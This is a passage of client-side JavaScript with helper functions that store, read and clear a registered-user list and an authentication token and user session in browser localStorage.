  localStorage.setItem("dcsi_registered_users_v1", JSON.stringify(DEFAULT_USERS));
  return JSON.parse(JSON.stringify(DEFAULT_USERS));
}

function saveStoredUsers(users) {
  localStorage.setItem("dcsi_registered_users_v1", JSON.stringify(users));
}

function getStoredAuthSession() {
  const token = localStorage.getItem("dcsi_auth_token");
  const userStr = localStorage.getItem("dcsi_auth_user");
  if (token && userStr) {
    try {
      return { token, user: JSON.parse(userStr) };
    } catch (e) {
      console.error("Failed to parse auth session", e);
    }
  }
  return null;
}

function saveStoredAuthSession(token, user) {
  localStorage.setItem("dcsi_auth_token", token);
  localStorage.setItem("dcsi_auth_user", JSON.stringify(user));
}

function clearStoredAuthSession() {
  localStorage.removeItem("dcsi_auth_token");
  localStorage.removeItem("dcsi_auth_user");
}

